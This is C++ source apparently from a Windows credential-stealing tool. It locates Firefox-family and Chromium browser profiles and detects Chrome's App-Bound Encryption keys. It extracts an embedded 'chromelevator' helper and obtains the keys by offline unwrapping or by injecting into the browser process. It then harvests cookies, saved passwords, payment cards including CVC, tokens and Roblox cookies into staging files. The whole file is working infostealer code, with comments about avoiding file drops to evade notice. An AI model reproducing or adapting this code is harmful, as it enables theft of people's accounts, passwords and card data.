#include "collector.hpp"

// ---------- ABE engine helper ----------

const std::vector<std::pair<std::string, std::string>> FIREFOX_PROFILES_SPEC = {
    {"Firefox", "Mozilla/Firefox/Profiles"},
    {"LibreWolf", "librewolf/Profiles"},
    {"Waterfox", "Waterfox/Profiles"},
    {"PaleMoon", "Pale Moon/Profiles"},
    {"SeaMonkey", "Mozilla/SeaMonkey/Profiles"},
    {"Thunderbird", "Thunderbird/Profiles"},
};

Counts& counts_for(const std::string& label) {
    for (auto& [k, v] : COUNT_LIST) if (k == label) return v;
    COUNT_LIST.emplace_back(label, Counts{});
    return COUNT_LIST.back().second;
}

std::vector<std::vector<std::string>> read_table_rows(const fs::path& path,
                                                      const std::vector<std::string>& headers) {
    std::vector<std::vector<std::string>> rows;
    std::error_code ec;
    if (!fs::exists(path, ec)) return rows;
    J data = parse_json_file(path);
    if (data.type != J::Obj) return rows;
    const J* arr = data.get("rows");
    if (!arr || arr->type != J::Arr) return rows;
    rows.reserve(arr->arr.size());
    for (const auto& item : arr->arr) {
        if (item.type != J::Obj) continue;
        std::vector<std::string> row;
        row.reserve(headers.size());
        for (const auto& header : headers) row.push_back(jstr(&item, header.c_str()));
        rows.push_back(std::move(row));
    }
    return rows;
}

bool extract_helper(const fs::path& dest) {
    HRSRC res = FindResourceW(nullptr, MAKEINTRESOURCEW(1), MAKEINTRESOURCEW(10));
    if (!res) {
        fs::path bundled = BASE / "tools" / "chromelevator_x64.exe";
        std::error_code ec;
        if (!fs::exists(bundled, ec)) return false;
        fs::copy_file(bundled, dest, fs::copy_options::overwrite_existing, ec);
        return !ec;
    }
    HGLOBAL data = LoadResource(nullptr, res);
    if (!data) return false;
    DWORD size = SizeofResource(nullptr, res);
    void* ptr = LockResource(data);
    if (!ptr || !size) return false;
    std::ofstream f(dest, std::ios::binary);
    f.write((const char*)ptr, size);
    f.close();
    return true;
}

std::vector<std::string> abe_browsers() {
    std::vector<std::string> names;
    for (const std::string& name : {"Chrome", "Edge", "ChromeSxS", "Brave"}) {
        auto it = std::find_if(CHROMIUM_SPECS.begin(), CHROMIUM_SPECS.end(),
                               [&](const BrowserRootSpec& s) { return s.name == name; });
        if (it == CHROMIUM_SPECS.end()) continue;
        auto roots = browser_roots_for_spec(*it);
        if (roots.empty()) continue;
        fs::path state = roots[0] / "Local State";
        if (!fs::exists(state)) continue;
        J obj = parse_json_file(state);
        const J* oc = obj.get("os_crypt");
        std::string a = jstr(oc, "app_bound_encrypted_key");
        std::string b = jstr(oc, "aster_app_bound_encrypted_key");
        if (!a.empty() || !b.empty()) names.push_back(name);
    }
    return names;
}


std::unordered_set<std::string> run_abe_engine(const fs::path& stage) {
    // No file drops: the elevator helper is never written or launched. Every
    // browser goes through the in-memory key routes (offline unwrap, then
    // injection into the browser process); a browser that resists both simply
    // yields no app-bound data.
    (void)stage;
    for (const auto& name : abe_browsers()) {
        std::string app;
        for (const auto& spec : CHROMIUM_SPECS) {
            if (spec.name != name) continue;
            auto roots = browser_roots_for_spec(spec);
            if (roots.empty()) break;
            J obj = parse_json_file(roots[0] / "Local State");
            app = jstr(obj.get("os_crypt"), "app_bound_encrypted_key");
            break;
        }
        if (app.empty()) continue;
        Bytes key = abe_key_offline(app, name);
        if (key.size() != 32) key = abe_key_inject_best(app, name, stage);
        if (key.size() == 32) {
            logmsg("ABE engine/" + name + ": key in memory");
        } else {
            logmsg("ABE engine/" + name + ": no in-memory key, skipped (no file drops)");
        }
    }
    cleanup_abe_launched();
    return {};
}


std::unordered_set<std::string> import_abe_outputs(const fs::path& stage, const fs::path& abe_out) {
    std::unordered_set<std::string> labels;
    std::error_code ec;
    if (!fs::exists(abe_out, ec)) return labels;
    struct Spec { std::string kind, filename; std::vector<std::string> headers; };
    std::vector<Spec> specs = {
        {"cookies", "cookies.json", {"host", "name", "path", "expires", "value"}},
        {"passwords", "passwords.json", {"origin", "username", "password"}},
        {"cards", "payments.json", {"name", "number", "month", "year", "cvc"}},
        {"cards", "cards.json", {"name", "number", "month", "year", "cvc"}},
        {"tokens", "tokens.json", {"service", "token", "binding_key"}},
    };
    std::unordered_map<std::string, std::vector<fs::path>> by_name;
    for (fs::recursive_directory_iterator it(abe_out, ec), end; it != end && !ec; it.increment(ec)) {
        if (!it->is_regular_file()) continue;
        std::string name = it->path().filename().string();
        if (name == "cookies.json" || name == "passwords.json" ||
            name == "payments.json" || name == "cards.json" || name == "tokens.json")
            by_name[name].push_back(it->path());
    }
    for (const auto& spec : specs) {
        auto bucket = by_name.find(spec.filename);
        if (bucket == by_name.end()) continue;
        for (const auto& src : bucket->second) {
            fs::path rel = fs::relative(src, abe_out, ec);
            std::string browser = rel.begin()->string();
            if (browser == "chrome") browser = "Chrome";
            else if (browser == "edge") browser = "Edge";
            else if (browser == "brave") browser = "Brave";
            std::string profile = std::next(rel.begin()) == rel.end() ? "Default" : std::next(rel.begin())->string();
            std::string label = browser + "_" + profile;
            labels.insert(label);
            J data = parse_json_file(src);
            std::vector<std::vector<std::string>> rows;
            if (data.type == J::Arr) {
                for (const auto& item : data.arr) {
                    if (spec.kind == "cookies")
                        rows.push_back({jstr(&item, "host"), jstr(&item, "name"), jstr(&item, "path"),
                                        format_time(jstr(&item, "expires")), readable(str_bytes(jstr(&item, "value")))});
                    else if (spec.kind == "passwords")
                        rows.push_back({jstr(&item, "url"), jstr(&item, "user"), readable(str_bytes(jstr(&item, "pass")))});
                    else if (spec.kind == "cards")
                        rows.push_back({jstr(&item, "name"), readable(str_bytes(jstr(&item, "number"))),
                                        jstr(&item, "month"), jstr(&item, "year"), readable(str_bytes(jstr(&item, "cvc")))});
                    else
                        rows.push_back({jstr(&item, "service"), readable(str_bytes(jstr(&item, "token"))),
                                        readable(str_bytes(jstr(&item, "binding_key")))});
                }
            }
            write_json_table(stage / "browser" / label / (spec.kind + ".json"), spec.headers, rows);
            if (spec.kind == "cookies") add_roblox_cookies(label, rows);
            int* target = nullptr;
            if (spec.kind == "cookies") target = &counts_for(label).cookies;
            else if (spec.kind == "passwords") target = &counts_for(label).passwords;
            else if (spec.kind == "cards") target = &counts_for(label).cards;
            else target = &counts_for(label).tokens;
            *target = std::max(*target, (int)rows.size());
            logmsg("ABE import/" + label + "/" + spec.kind + ": " + std::to_string(rows.size()));
        }
    }
    return labels;
}

std::string json_string(const std::string& text) {
    static const char* hex = "0123456789abcdef";
    std::string out = "\"";
    for (unsigned char c : text) {
        if (c == '"' || c == '\\') { out += '\\'; out += (char)c; }
        else if (c == '\n') out += "\\n";
        else if (c == '\r') out += "\\r";
        else if (c == '\t') out += "\\t";
        else if (c < 0x20) { out += "\\u00"; out += hex[c >> 4]; out += hex[c & 15]; }
        else out += (char)c;
    }
    return out + "\"";
}
